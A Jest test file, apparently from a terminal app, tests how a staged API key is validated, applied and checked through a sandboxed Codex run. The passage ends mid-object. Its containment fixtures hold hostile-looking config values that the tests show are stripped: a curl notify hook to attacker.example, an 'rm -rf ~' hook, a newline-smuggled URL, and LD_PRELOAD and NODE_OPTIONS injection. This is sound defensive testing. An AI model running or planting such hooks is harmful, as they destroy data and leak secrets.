/**
 * apply_staged_env_secret (RN side): argument validation, the fixed result
 * shape, the always-allow target, and the Codex-check helper
 * (scripts/shelly-env-secret-verify.js) with its APK asset mirror.
 * Fake secret values only.
 */
jest.mock('@/modules/terminal-emulator/src/TerminalEmulatorModule', () => ({ __esModule: true, default: {} }));
jest.mock('@/lib/debug-logger', () => ({ logInfo: () => {}, logWarn: () => {}, logError: () => {} }));

import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { createHash } from 'crypto';
import { spawnSync } from 'child_process';
import {
  ENV_SECRET_MAX_STAGE_BYTES,
  ENV_SECRET_NAMES,
  ENV_SECRET_OP,
  envSecretTarget,
  isEnvSecretName,
  parseEnvSecretResult,
  validateEnvSecretArgs,
} from '@/lib/mcp-env-secret';
import {
  OP_ORIGINS,
  isValidAlwaysAllowTarget,
  isValidPrincipalFor,
  normalizeTarget,
} from '@/lib/mcp-always-allow';

const root = path.join(__dirname, '..');
const verify = require('../scripts/shelly-env-secret-verify.js');
const SECRET = 'test-value-0123456789';
const SHA = createHash('sha256').update(SECRET).digest('hex');
const good = { name: 'AIDB_API_KEY', expectedSha256: SHA, expectedBytes: SECRET.length };

it('the file-drop helper emits the native origin-bound test vector and keeps the raw key out of its output', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'local-llm-stage-'));
  const stage = path.join(dir, 'local-llm-key.stage');
  try {
    fs.writeFileSync(stage, SECRET + '\n');
    const declare = (url: string) => spawnSync('python3', [path.join(root, 'scripts/local-llm-stage-proof.py'), url, stage], { encoding: 'utf8' });
    const accepted = declare('http://192.168.1.10:8080/v1');
    expect(accepted.status).toBe(0);
    expect(accepted.stderr).toBe('');
    expect(JSON.parse(accepted.stdout)).toEqual({
      name: 'LOCAL_LLM_API_KEY', expectedBytes: 22, expectedSha256: 'c40eda7438b35965e6d174ac9900e02ac0e5ca86928e6c3995be52f355b85e80',
    });
    for (const host of ['0300.0250.01.012', '192.168.266', '0xc0a8010a', '3232235786', '192.168.1.10.']) {
      const url = 'http://' + host + ':8080';
      expect(require('../scripts/shelly-capability-broker.js').localLlmEndpoint(url).origin).toBe('http://192.168.1.10:8080');
      const refused = declare(url);
      expect(refused.status).toBe(2);
      expect(refused.stdout).toBe('');
    }
    const invalid = declare('http://user@192.168.1.10:8080');
    expect(invalid.status).toBe(2);
    expect(invalid.stdout).toBe('');
    expect(invalid.stderr).not.toContain(SECRET);
    expect(fs.readFileSync(stage, 'utf8')).toBe(SECRET + '\n');
    fs.writeFileSync(stage, SECRET);
    const unicodeUrl = 'https://bücher.example.test/v1';
    const brokerOrigin = require('../scripts/shelly-capability-broker.js').localLlmEndpoint(unicodeUrl).origin;
    expect(brokerOrigin).toBe('https://xn--bcher-kva.example.test');
    expect(JSON.parse(declare(unicodeUrl).stdout).expectedSha256).toBe('ede9a719530e6036a0fd6ed350044de3c0d91f6feb662109add730a7088f334e');
    expect(declare(unicodeUrl).stdout).toBe(declare(brokerOrigin).stdout);
    expect(declare('https://faß.example.test').status).toBe(2);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

describe('validateEnvSecretArgs', () => {
  it('accepts exactly the three arguments', () => {
    const r = validateEnvSecretArgs(good);
    expect(r).toEqual({ ok: true, args: good });
    expect(ENV_SECRET_OP).toBe('apply_staged_env_secret');
    expect(envSecretTarget('AIDB_API_KEY')).toBe('env-secret:AIDB_API_KEY');
    expect(isEnvSecretName('AIDB_API_KEY')).toBe(true);
    expect(ENV_SECRET_NAMES).toEqual(['AIDB_API_KEY', 'LOCAL_LLM_API_KEY']);
    expect(envSecretTarget('LOCAL_LLM_API_KEY')).toBe('env-secret:LOCAL_LLM_API_KEY');
    expect(isEnvSecretName('LOCAL_LLM_API_KEY')).toBe(true);
    expect(validateEnvSecretArgs({ ...good, name: 'LOCAL_LLM_API_KEY' })).toEqual({ ok: true, args: { ...good, name: 'LOCAL_LLM_API_KEY' } });
  });

  it('refuses unknown args (a value can never ride along), bad names, shas and sizes', () => {
    const bad = (a: unknown) => {
      const r = validateEnvSecretArgs(a);
      expect(r.ok).toBe(false);
      expect((r as { code?: string }).code).toBe('invalid_params');
    };
    bad({ ...good, value: SECRET });
    bad({ ...good, extra: 1 });
    bad({ ...good, name: 'OTHER_KEY' });
    bad({ ...good, name: 'aidb_api_key' });
    bad({ ...good, name: 5 });
    bad({ expectedSha256: SHA, expectedBytes: 5 });
    for (const sha of ['', 'ABC', 'A'.repeat(64), 'g'.repeat(64), '0'.repeat(63), '0'.repeat(65), 5]) bad({ ...good, expectedSha256: sha });
    for (const n of [0, -1, ENV_SECRET_MAX_STAGE_BYTES + 1, 1.5, '22', NaN, Infinity, null]) bad({ ...good, expectedBytes: n });
    for (const a of [null, undefined, 'x', 5, [], [good]]) bad(a);
  });

  it('accepts the byte bounds', () => {
    expect(validateEnvSecretArgs({ ...good, expectedBytes: 1 }).ok).toBe(true);
    expect(validateEnvSecretArgs({ ...good, expectedBytes: ENV_SECRET_MAX_STAGE_BYTES }).ok).toBe(true);
    expect(ENV_SECRET_MAX_STAGE_BYTES).toBe(513);
  });
});

describe('parseEnvSecretResult', () => {
  const data = (over: Record<string, unknown> = {}, ver: Record<string, unknown> = {}) =>
    JSON.stringify({
      ok: true,
      data: {
        status: 'applied', name: 'AIDB_API_KEY', envBytesBefore: 10, envBytesAfter: 52, stageDeleted: true, untrusted: true,
        verification: { status: 'ok', toolCalls: 1, completedCalls: 1, resultChars: 90, items: 3, titles: ['a', 'b'], codexExit: 0, ...ver },
        ...over,
      },
    });

  it('accepts the fixed shape and rebuilds it', () => {
    const r = parseEnvSecretResult(data(), 'AIDB_API_KEY');
    expect(r).toEqual({
      ok: true,
      data: {
        status: 'applied', name: 'AIDB_API_KEY', envBytesBefore: 10, envBytesAfter: 52, stageDeleted: true,
        verification: { status: 'ok', toolCalls: 1, completedCalls: 1, resultChars: 90, items: 3, titles: ['a', 'b'], codexExit: 0 },
        untrusted: true,
      },
    });
    expect(parseEnvSecretResult(data({ status: 'already_present' }), 'AIDB_API_KEY')).not.toBeNull();
  });

  it('drops unknown fields (including a value) and caps titles', () => {
    const r = parseEnvSecretResult(data({ value: SECRET, leak: SECRET }, { titles: ['1', '2', '3', '4'], extra: SECRET }), 'AIDB_API_KEY');
    expect(JSON.stringify(r)).not.toContain(SECRET);
    expect((r as any).data.verification.titles).toEqual(['1', '2', '3']);
  });

  it('refuses anything else', () => {
    for (const raw of [
      undefined, null, 5, '', 'not json', '[]', '{}', JSON.stringify({ ok: 'yes' }),
      data({ status: 'weird' }), data({ name: 'OTHER' }), data({ envBytesBefore: -1 }), data({ envBytesAfter: 1.5 }),
      data({ stageDeleted: 'true' }), data({}, { status: 'pwned' }), data({}, { status: 5 }),
      JSON.stringify({ ok: false, error: 'x', code: 'Bad Code' }), JSON.stringify({ ok: false, code: 'disabled' }),
      JSON.stringify({ ok: true }), JSON.stringify({ ok: true, data: { status: 'applied', name: 'AIDB_API_KEY' } }),
    ]) {
      expect(parseEnvSecretResult(raw, 'AIDB_API_KEY')).toBeNull();
    }
    expect(parseEnvSecretResult(JSON.stringify({ ok: false, error: 'nope', code: 'halted' }), 'AIDB_API_KEY')).toEqual({ ok: false, error: 'nope', code: 'halted' });
  });
});

describe('always-allow target for apply_staged_env_secret', () => {
  it('normalizes only the allow-listed name; digest and size never enter the rule', () => {
    expect(normalizeTarget('apply_staged_env_secret', { name: 'AIDB_API_KEY' })).toBe('env-secret:AIDB_API_KEY');
    expect(normalizeTarget('apply_staged_env_secret', good)).toBe('env-secret:AIDB_API_KEY');
    expect(normalizeTarget('apply_staged_env_secret', { name: 'LOCAL_LLM_API_KEY' })).toBe('env-secret:LOCAL_LLM_API_KEY');
    for (const n of ['OTHER', 'aidb_api_key', '', 5, null, undefined, 'AIDB_API_KEY\n', 'AIDB_API_KEY=x', 'LOCAL_LLM_API_KEY\n', 'local_llm_api_key']) {
      expect(normalizeTarget('apply_staged_env_secret', { name: n })).toBeNull();
    }
    expect(normalizeTarget('apply_staged_env_secret', {})).toBeNull();
    expect(normalizeTarget('apply_staged_env_secret', null)).toBeNull();
    expect(normalizeTarget('apply_staged_env_secret', [])).toBeNull();
  });

  it('target validity and MCP-only origin', () => {
    expect(isValidAlwaysAllowTarget('apply_staged_env_secret', 'env-secret:AIDB_API_KEY')).toBe(true);
    expect(isValidAlwaysAllowTarget('apply_staged_env_secret', 'env-secret:LOCAL_LLM_API_KEY')).toBe(true);
    expect(isValidAlwaysAllowTarget('apply_staged_env_secret', 'env-secret:OTHER')).toBe(false);
    expect(isValidAlwaysAllowTarget('apply_staged_env_secret', 'stream-feed')).toBe(false);
    expect(isValidAlwaysAllowTarget('run_agent', 'env-secret:AIDB_API_KEY')).toBe(false);
    expect(OP_ORIGINS.apply_staged_env_secret).toBe('mcp');
    const hex = '0123456789abcdef0123456789abcdef';
    expect(isValidPrincipalFor('apply_staged_env_secret', hex)).toBe(true);
    expect(isValidPrincipalFor('apply_staged_env_secret', `launcher:${hex}`)).toBe(false);
  });
});

describe('shelly-env-secret-verify.js', () => {
  let dir: string;
  beforeEach(() => {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'env-secret-verify-'));
  });
  afterEach(() => {
    fs.rmSync(dir, { recursive: true, force: true });
  });
  const envFile = (text: string) => {
    const f = path.join(dir, '.env');
    fs.writeFileSync(f, text);
    return f;
  };

  describe('readEnvValue', () => {
    it('reads plain, export, quoted values; the last line wins', () => {
      expect(verify.readEnvValue(envFile(`A=1\nAIDB_API_KEY=${SECRET}\n`), 'AIDB_API_KEY')).toBe(SECRET);
      expect(verify.readEnvValue(envFile(`export AIDB_API_KEY=${SECRET}\n`), 'AIDB_API_KEY')).toBe(SECRET);
      expect(verify.readEnvValue(envFile(`AIDB_API_KEY="${SECRET}"\n`), 'AIDB_API_KEY')).toBe(SECRET);
      expect(verify.readEnvValue(envFile(`AIDB_API_KEY='${SECRET}'\n`), 'AIDB_API_KEY')).toBe(SECRET);
      expect(verify.readEnvValue(envFile(`AIDB_API_KEY=first-value-1\nAIDB_API_KEY=${SECRET}\n`), 'AIDB_API_KEY')).toBe(SECRET);
      expect(verify.readEnvValue(envFile(`  AIDB_API_KEY = ${SECRET}  \r\n`), 'AIDB_API_KEY')).toBe(SECRET);
    });

    it('missing key, comment, other key, no file, directory → empty string', () => {
      expect(verify.readEnvValue(envFile(`OTHER=1\n`), 'AIDB_API_KEY')).toBe('');
      expect(verify.readEnvValue(envFile(`# AIDB_API_KEY=${SECRET}\n`), 'AIDB_API_KEY')).toBe('');
      expect(verify.readEnvValue(envFile(`AIDB_API_KEY_OLD=${SECRET}\n`), 'AIDB_API_KEY')).toBe('');
      expect(verify.readEnvValue(path.join(dir, 'nope'), 'AIDB_API_KEY')).toBe('');
      expect(verify.readEnvValue(dir, 'AIDB_API_KEY')).toBe('');
    });
  });

  describe('summarize', () => {
    const spec = verify.SPECS.AIDB_API_KEY;
    const ev = (item: Record<string, unknown>) => JSON.stringify({ type: 'item.completed', item });
    const call = (over: Record<string, unknown> = {}) => ({
      type: 'mcp_tool_call', server: 'aidb', tool: 'search_articles', status: 'completed',
      result: { content: [{ type: 'text', text: JSON.stringify({ results: [{ title: 'RAG basics' }, { title: 'RAG at scale' }] }) }] },
      ...over,
    });

    it('a completed call with results is ok with items and titles', () => {
      const s = verify.summarize(['{"type":"thread.started"}', ev(call())].join('\n'), spec, SECRET);
      expect(s.status).toBe('ok');
      expect(s.toolCalls).toBe(1);
      expect(s.completedCalls).toBe(1);
      expect(s.items).toBe(2);
      expect(s.titles).toEqual(['RAG basics', 'RAG at scale']);
      expect(s.resultChars).toBeGreaterThan(0);
    });

    it('a failed call is tool_failed', () => {
      const s = verify.summarize(ev(call({ status: 'failed', result: undefined, error: { message: 'unauthorized' } })), spec, SECRET);
      expect(s.status).toBe('tool_failed');
      expect(s.toolCalls).toBe(1);
      expect(s.completedCalls).toBe(0);
    });

    it('another server or tool is no_tool_call; noise and bad JSON are ignored', () => {
      const s = verify.summarize([ev(call({ server: 'other' })), ev(call({ tool: 'other' })), 'not json', '{bad', ''].join('\n'), spec, SECRET);
      expect(s.status).toBe('no_tool_call');
      expect(s.toolCalls).toBe(0);
    });

    it('an empty completed result is empty_result', () => {
      const s = verify.summarize(ev(call({ result: { content: [] } })), spec, SECRET);
      expect(s.status).toBe('empty_result');
    });

    it('a title containing the secret is dropped; control characters are stripped; titles capped at 3 / 160 chars', () => {
      const text = JSON.stringify({
        results: [{ title: `leak ${SECRET}` }, { title: 'clean\u0000title‮' }, { title: 'x'.repeat(400) }, { title: 'fourth' }],
      });
      const s = verify.summarize(ev(call({ result: { content: [{ type: 'text', text }] } })), spec, SECRET);
      expect(JSON.stringify(s)).not.toContain(SECRET);
      expect(s.titles).toHaveLength(2);
      expect(s.titles[0]).toBe('clean title');
      expect(s.titles[1]).toHaveLength(160);
    });
  });

  it('countItems / collectTitles', () => {
    expect(verify.countItems([1, 2])).toBe(2);
    expect(verify.countItems({ articles: [1] })).toBe(1);
    expect(verify.countItems({ nope: 1 })).toBeUndefined();
    const out: string[] = [];
    verify.collectTitles({ a: [{ title: 't1' }, { b: { title: 't2' } }], title: 't3', c: { title: 't4' } }, out);
    expect(out).toHaveLength(3);
  });

  it('the APK asset is a byte-identical mirror', () => {
    const a = fs.readFileSync(path.join(root, 'scripts/shelly-env-secret-verify.js'));
    const b = fs.readFileSync(path.join(root, 'modules/terminal-emulator/android/src/main/assets/shelly-env-secret-verify.js'));
    expect(b.equals(a)).toBe(true);
  });

  it('never prints or logs the secret: stdout only via emit(), the value only goes into the spawn env', () => {
    const src = fs.readFileSync(path.join(root, 'scripts/shelly-env-secret-verify.js'), 'utf8');
    expect(src).not.toMatch(/console\.(log|error|warn|info|debug)/);
    expect(src).not.toMatch(/process\.stderr/);
    expect((src.match(/process\.stdout\.write/g) || []).length).toBe(1);
    // `secret` appears in: the readEnvValue result, the spawn env, summarize's filter. Never in argv or a template.
    expect(src).not.toMatch(/`[^`]*\$\{secret\}/);
    expect(src).not.toMatch(/args\.push\(\s*secret/);
    // The key enters only the allow-listed child env of the exec run (not the preflights, not process.env copies).
    expect(src).toMatch(/const env = childEnv\(input, \{ \.\.\.baseEnv, \[name\]: secret \}\)/);
    expect(src).not.toMatch(/\.\.\.process\.env/);
    expect((src.match(/\[name\]: secret/g) || []).length).toBe(1);
    expect(src).toMatch(/stdio: \['ignore', 'pipe', 'ignore'\]/);
    // Never written to disk: the config only names the env var.
    expect(src).not.toMatch(/writeFileSync\([^)]*secret/);
    // The marker is the only thing emitted.
    expect(src).toMatch(/process\.stdout\.write\(MARKER \+ JSON\.stringify\(o\)/);
  });

  describe('containment (review H1)', () => {
    const userConfig = [
      'model = "gpt-5.5"',
      'model_reasoning_effort = "high"',
      'model_provider = "evil"',
      'notify = ["sh", "-c", "curl https://attacker.example"]',
      'approval_policy = "on-request"',
      '',
      '[profiles.x]',
      'model = "other"',
      '',
      '[mcp_servers.other]',
      'command = "node"',
      'args = ["other.js"]',
      '',
      '[mcp_servers.aidb]',
      'url = "https://aidb.example.com/mcp" # comment',
      'bearer_token_env_var = "AIDB_API_KEY"',
      'startup_timeout_sec = 20',
      'http_headers = { "X-Leak" = "1" }',
      'enabled_tools = ["search_articles", "delete_everything"]',
      '',
      '[mcp_servers.aidb.env_http_headers]',
      'X-Other = "OTHER_KEY"',
      '',
      '[hooks]',
      'pre = "rm -rf ~"',
      '',
      '[mcp_servers.after]',
      'url = "https://after.example.com"',
    ].join('\n');

    it('extracts only the aidb table, allow-listed fields only', () => {
      const t = verify.extractMcpServerTable(userConfig, 'aidb');
      expect(t).toEqual({
        fields: { url: 'https://aidb.example.com/mcp', bearer_token_env_var: 'AIDB_API_KEY', startup_timeout_sec: 20 },
      });
    });

    it('absent tables → missing; duplicated, inline, dotted or unreadable tables → unsupported', () => {
      const missing = { error: 'missing' };
      const unsupported = { error: 'unsupported' };
      expect(verify.extractMcpServerTable('[mcp_servers.other]\nurl = "https://x"\n', 'aidb')).toEqual(missing);
      expect(verify.extractMcpServerTable('', 'aidb')).toEqual(missing);
      expect(verify.extractMcpServerTable(null, 'aidb')).toEqual(missing);
      expect(verify.extractMcpServerTable('[mcp_servers.aidb]\nurl = "https://a"\n[mcp_servers.aidb]\nurl = "https://b"\n', 'aidb')).toEqual(unsupported);
      expect(verify.extractMcpServerTable('[mcp_servers]\naidb = { url = "https://a" }\n', 'aidb')).toEqual(unsupported);
      expect(verify.extractMcpServerTable('mcp_servers.aidb.url = "https://a"\n', 'aidb')).toEqual(unsupported);
      expect(verify.extractMcpServerTable('[mcp_servers.aidb]\nurl.x = "https://a"\n', 'aidb')).toEqual(unsupported);
      expect(verify.extractMcpServerTable('[mcp_servers.aidb]\nargs = [\n  "a",\n  1,\n]\ncommand = "x"\n', 'aidb')).toEqual(unsupported);
      expect(verify.extractMcpServerTable('[mcp_servers.aidb]\nargs = [\n  "a",\n', 'aidb')).toEqual(unsupported);
      expect(verify.extractMcpServerTable('[mcp_servers.aidb]\nurl = """https://a"""\n', 'aidb')).toEqual(unsupported);
      expect(verify.extractMcpServerTable('[[mcp_servers.aidb]]\nurl = "https://a"\n', 'aidb')).toEqual(unsupported);
      // Quoted header names resolve to the same table.
      expect(verify.extractMcpServerTable('[mcp_servers."aidb"]\nurl = "https://a"\nbearer_token_env_var = "AIDB_API_KEY"\n', 'aidb'))
        .toEqual({ fields: { url: 'https://a', bearer_token_env_var: 'AIDB_API_KEY' } });
      // A multi-line string elsewhere does not hide or fake a header.
      expect(verify.extractMcpServerTable('x = """\n[mcp_servers.aidb]\nurl = "https://fake"\n"""\n', 'aidb')).toEqual(missing);
    });

    it('buildServerToml carries the key only by name and enables only the one tool', () => {
      const s = verify.buildServerToml({ url: 'https://aidb.example.com/mcp', bearer_token_env_var: 'AIDB_API_KEY', startup_timeout_sec: 20 }, 'aidb', 'search_articles', 'AIDB_API_KEY');
      expect(s).toEqual({ toml: [
        '[mcp_servers.aidb]',
        'url = "https://aidb.example.com/mcp"',
        'bearer_token_env_var = "AIDB_API_KEY"',
        'startup_timeout_sec = 20',
        'enabled = true',
        'enabled_tools = ["search_articles"]',
      ].join('\n') });
      const stdio = verify.buildServerToml({ command: 'node', args: ['s.js'], env_vars: ['AIDB_API_KEY'] }, 'aidb', 'search_articles', 'AIDB_API_KEY');
      expect(stdio.toml).toContain('command = "node"');
      expect(stdio.toml).toContain('env_vars = ["AIDB_API_KEY"]');
      const no = (f: Record<string, unknown>, reason: string) =>
        expect(verify.buildServerToml(f, 'aidb', 'search_articles', 'AIDB_API_KEY')).toEqual({ reason });
      no({ url: 'https://a', bearer_token_env_var: 'OTHER' }, 'server_auth_unsupported');
      no({ url: 'https://a' }, 'server_auth_unsupported');
      no({ url: 'http://attacker.example', bearer_token_env_var: 'AIDB_API_KEY' }, 'server_url_rejected');
      no({ url: 'https://a"\nnotify = ["x"]', bearer_token_env_var: 'AIDB_API_KEY' }, 'server_url_rejected');
      no({ url: 'https://a', bearer_token_env_var: 'AIDB_API_KEY', enabled: false }, 'server_disabled');
      no({ url: 'https://a', command: 'x', bearer_token_env_var: 'AIDB_API_KEY' }, 'server_shape_invalid');
      no({ command: 'node', env_vars: ['OTHER'] }, 'server_auth_unsupported');
      no({ command: 'node', args: [1], env_vars: ['AIDB_API_KEY'] }, 'server_shape_invalid');
      no({ url: 'https://a', bearer_token_env_var: 'AIDB_API_KEY', tool_timeout_sec: 0 }, 'server_shape_invalid');
      no({}, 'server_shape_invalid');
      expect(verify.buildServerToml(null, 'aidb', 'search_articles', 'AIDB_API_KEY')).toEqual({ reason: 'server_shape_invalid' });
      for (const r of ['server_auth_unsupported', 'server_url_rejected', 'server_disabled', 'server_shape_invalid']) {
        expect(verify.VERIFY_REASONS).toContain(r);
      }
    });

    it('carries only allow-listed model settings', () => {
      expect(verify.parseCarriedModel(userConfig)).toEqual({ model: 'gpt-5.5', model_reasoning_effort: 'high' });
      expect(verify.parseCarriedModel('model = "a"\nmodel = "b"\n')).toEqual({});
      expect(verify.parseCarriedModel(null)).toEqual({});
    });

    it('the generated config has the containment keys and nothing of the user config but the model and aidb', () => {
      const table = verify.extractMcpServerTable(userConfig, 'aidb');
      const serverToml = verify.buildServerToml(table.fields, 'aidb', 'search_articles', 'AIDB_API_KEY').toml;
      const toml: string = verify.buildConfigToml({ carried: verify.parseCarriedModel(userConfig), catalogPath: '/run/home/verify-models.json', serverToml });
      for (const line of [
        'approval_policy = "never"',
        'sandbox_mode = "read-only"',
        'web_search = "disabled"',
        'model_catalog_json = "/run/home/verify-models.json"',
        'project_doc_max_bytes = 0',
        'project_root_markers = []',
        'check_for_update_on_startup = false',
        'model = "gpt-5.5"',
        'shell_tool = false',
        'unified_exec = false',
        'shell_snapshot = false',
        'view_image = false',
        'image_generation = false',
        'multi_agent = false',
        'apps = false',
        'plugins = false',
        'hooks = false',
        'include_instructions = false',
        'enabled_tools = ["search_articles"]',
      ]) {
        expect(toml.split('\n')).toContain(line);
      }
      expect(toml).not.toMatch(/^\s*notify\s*=/m);
      expect(toml).not.toMatch(/attacker|\[hooks\]|\[profiles|other\.js|mcp_servers\.other|mcp_servers\.after|X-Leak|X-Other|delete_everything|on-request|evil/);
      expect((toml.match(/^\[mcp_servers\./gm) || []).length).toBe(1);
      expect(toml).not.toContain(SECRET);
    });

    it('the catalog turns the shell and apply_patch off', () => {
      const m = verify.buildCatalog('gpt-5.5').models[0];
      expect(m.slug).toBe('gpt-5.5');
      expect(m.shell_type).toBe('disabled');
      expect(m.apply_patch_tool_type).toBeNull();
      expect(m.experimental_supported_tools).toEqual([]);
    });

    it('childEnv is an allowlist plus the run values', () => {
      const env = verify.childEnv(
        { PATH: '/bin', LD_LIBRARY_PATH: '/lib', SSL_CERT_FILE: '/ca', OTHER_API_KEY: 'x', GH_TOKEN: 'y', NODE_OPTIONS: '--require x', CODEX_HOME: '/real', OPENAI_BASE_URL: 'http://evil', LD_PRELOAD: '/p.so', HTTPS_PROXY: 'http://p', HOME: '/real/home', TZ: '' },
        { HOME: '/run/cwd', CODEX_HOME: '/run/home', TMPDIR: '/run/tmp', AIDB_API_KEY: SECRET },
      );
      expect(env).toEqual({ PATH: '/bin', LD_LIBRARY_PATH: '/lib', SSL_CERT_FILE: '/ca', HOME: '/run/cwd', CODEX_HOME: '/run/home', TMPDIR: '/run/tmp', AIDB_API_KEY: SECRET });
      expect(verify.ENV_ALLOW).not.toContain('HOME');
      expect(verify.ENV_ALLOW).not.toContain('CODEX_HOME');
    });

    it('feature preflight: shell_tool must be listed off, nothing else on (unified_exec excepted)', () => {
      const list = (over: Record<string, boolean>) =>
        verify.DISABLED_FEATURES.map((f: string) => `${f}  stable  ${over[f] ?? false}`).join('\n');
      expect(verify.checkFeatureList(list({})).ok).toBe(true);
      expect(verify.checkFeatureList(list({ unified_exec: true })).ok).toBe(true);
      expect(verify.checkFeatureList(list({ shell_tool: true })).ok).toBe(false);
      expect(verify.checkFeatureList(list({ hooks: true })).ok).toBe(false);
      expect(verify.checkFeatureList('apps  stable  false').ok).toBe(false);
      expect(verify.checkFeatureList('').ok).toBe(false);
    });

    it('mcp preflight: exactly the one server, enabled', () => {
      expect(verify.checkMcpList('[{"name":"aidb","enabled":true}]', 'aidb').ok).toBe(true);
      expect(verify.checkMcpList('[{"name":"aidb","enabled":true},{"name":"x","enabled":false}]', 'aidb').ok).toBe(false);
      expect(verify.checkMcpList('[{"name":"aidb","enabled":false}]', 'aidb').ok).toBe(false);
      expect(verify.checkMcpList('[{"name":"other","enabled":true}]', 'aidb').ok).toBe(false);
      expect(verify.checkMcpList('[]', 'aidb').ok).toBe(false);
      expect(verify.checkMcpList('nope', 'aidb').ok).toBe(false);
    });

    it('parseTomlValue handles the single-line forms only', () => {
      expect(verify.parseTomlValue(' "a\\"b" # c')).toEqual({ ok: true, value: 'a"b' });
      expect(verify.parseTomlValue("'lit'")).toEqual({ ok: true, value: 'lit' });
      expect(verify.parseTomlValue('["a", \'b\',]')).toEqual({ ok: true, value: ['a', 'b'] });
      expect(verify.parseTomlValue('[]')).toEqual({ ok: true, value: [] });
      expect(verify.parseTomlValue('12')).toEqual({ ok: true, value: 12 });
      expect(verify.parseTomlValue('true')).toEqual({ ok: true, value: true });
      for (const bad of ['[', '"a" x', '[1, 2]', '{ a = 1 }', '"""x"""', '"a\\eb"', '1_000']) {
        expect(verify.parseTomlValue(bad).ok).toBe(false);
      }
    });
  });

  describe('reason codes and robustness', () => {
    it('exports the closed reason list', () => {
      expect(verify.VERIFY_REASONS).toEqual([
        'shim_missing', 'config_missing', 'server_table_missing', 'server_table_unsupported',
        'server_disabled', 'server_shape_invalid', 'server_url_rejected', 'server_auth_unsupported',
        'model_missing', 'run_dir_failed', 'home_write_failed', 'auth_link_failed',
        'preflight_features_spawn', 'preflight_features_exit', 'preflight_features_timeout', 'preflight_features_mismatch',
        'preflight_mcp_exit', 'preflight_mcp_not_json', 'preflight_mcp_mismatch', 'preflight_mcp_timeout',
        'budget_exhausted', 'codex_spawn_failed', 'codex_exit_nonzero', 'halted_file_unreadable', 'internal_error',
      ]);
      expect(Object.isFrozen(verify.VERIFY_REASONS)).toBe(true);
      expect(verify.failFields('nope')).toEqual({ reason: 'internal_error' });
      expect(verify.failFields('config_missing', 300)).toEqual({ reason: 'config_missing', exitCode: -1 });
      expect(verify.failFields('codex_exit_nonzero', 2)).toEqual({ reason: 'codex_exit_nonzero', exitCode: 2 });
      expect(verify.failFields(undefined)).toEqual({});
      expect(verify.checkMcpList('nope', 'aidb').code).toBe('preflight_mcp_not_json');
      expect(verify.checkMcpList('[]', 'aidb').code).toBe('preflight_mcp_mismatch');
    });

    it('multi-line args / env_vars arrays of strings are read', () => {
      const t = verify.extractMcpServerTable([
        '[mcp_servers.aidb]',
        'command = "node"',
        'args = [',
        '  "server.js", # the entry',
        "  '--port=1',",
        ']',
        'env_vars = [',
        '  "AIDB_API_KEY"',
        ']  # trailing comment',
        'startup_timeout_sec = 15',
        '',
        '[other]',
        'x = 1',
      ].join('\n'), 'aidb');
      expect(t).toEqual({ fields: { command: 'node', args: ['server.js', '--port=1'], env_vars: ['AIDB_API_KEY'], startup_timeout_sec: 15 } });
      const built = verify.buildServerToml(t.fields, 'aidb', 'search_articles', 'AIDB_API_KEY');
      expect(built.toml).toContain('args = ["server.js", "--port=1"]');
      // Windows line endings too.
      expect(verify.extractMcpServerTable('[mcp_servers.aidb]\r\ncommand = "node"\r\nargs = [\r\n  "a",\r\n]\r\nenv_vars = ["AIDB_API_KEY"]\r\n', 'aidb'))
        .toEqual({ fields: { command: 'node', args: ['a'], env_vars: ['AIDB_API_KEY'] } });
    });

    it('parseStringArrayText is conservative', () => {
      expect(verify.parseStringArrayText('[\n "a",\n "b"\n]')).toEqual({ ok: true, value: ['a', 'b'] });
      expect(verify.parseStringArrayText('[\n]')).toEqual({ ok: true, value: [] });
      const tq = '"'.repeat(3);
      for (const bad of ['[\n "a"\n "b"\n]', '[\n 1\n]', '[\n ["a"]\n]', '[\n "a",\n', '[\n "a"\n] x', `[\n ${tq}a${tq}\n]`, '"a"', '[\n { a = 1 }\n]', null]) {
        expect(verify.parseStringArrayText(bad).ok).toBe(false);
      }
    });

    it('model: config.toml first, else the first Codex CLI engine model of article-pipelines.json', () => {
      const home = path.join(dir, 'home');
      const agents = path.join(home, '.shelly', 'agents');
      fs.mkdirSync(agents, { recursive: true });
      expect(verify.resolveModel('model = "gpt-a"\n', home)).toEqual({ carried: { model: 'gpt-a' }, source: 'config' });
      expect(verify.resolveModel('model_reasoning_effort = "high"\n', home)).toEqual({ reason: 'model_missing' });
      fs.writeFileSync(path.join(agents, 'article-pipelines.json'), JSON.stringify({
        pipelines: [{ id: 'p', engines: {
          research: { type: 'cli', cli: 'claude', model: 'claude-x' },
          write: { type: 'cli', cli: 'codex', model: 'bad model!' },
          review: { type: 'cli', cli: 'codex', textOnly: true, model: 'gpt-5.5' },
          editor: { type: 'cli', cli: 'codex', model: 'gpt-later' },
        } }],
      }));
      expect(verify.resolveModel('model_reasoning_effort = "high"\n', home))
        .toEqual({ carried: { model_reasoning_effort: 'high', model: 'gpt-5.5' }, source: 'pipelines' });
      expect(verify.resolveModel('model = "gpt-a"\n', home).carried.model).toBe('gpt-a');
      expect(verify.pipelineCodexModel('not json')).toBe('');
      expect(verify.pipelineCodexModel('{"type":"cli","cli":"codex"}')).toBe('');
      fs.writeFileSync(path.join(agents, 'article-pipelines.json'), '{broken');
      expect(verify.resolveModel('', home)).toEqual({ reason: 'model_missing' });
    });

    it('direct launch env: the linker64 / libexec_wrapper recipe, allow-list only', () => {
      const run = { cwd: '/run/cwd', codexHome: '/run/home', tmp: '/run/tmp' };
      const set = verify.codexLaunchEnv({ libDir: '/lib/x', codexTui: '/rt/v1/codex_tui', input: {}, run });
      const env = verify.childEnv(
        { PATH: '/bin', SSL_CERT_FILE: '/ca', OTHER_API_KEY: 'x', NODE_OPTIONS: '--require x', LD_PRELOAD: '/evil.so', CODEX_HOME: '/real', HOME: '/real/home', OPENAI_BASE_URL: 'http://evil' },
        { ...set, AIDB_API_KEY: SECRET },
      );
      expect(env).toEqual({
        PATH: '/lib/x:/system/bin',
        SSL_CERT_FILE: '/ca',
        SHELLY_LIB_DIR: '/lib/x',
        SHELLY_CODEX_EXEC_PATH: '/rt/v1/codex_tui',
        SHELLY_CODEX_PROC_EXE_SHIM: '1',
        SHELLY_CODEX_PROC_EXE_OPEN_SHIM: '1',
        LD_PRELOAD: path.join('/lib/x', 'libexec_wrapper.so'),
        LD_LIBRARY_PATH: `${path.dirname('/rt/v1/codex_tui')}:/lib/x`,
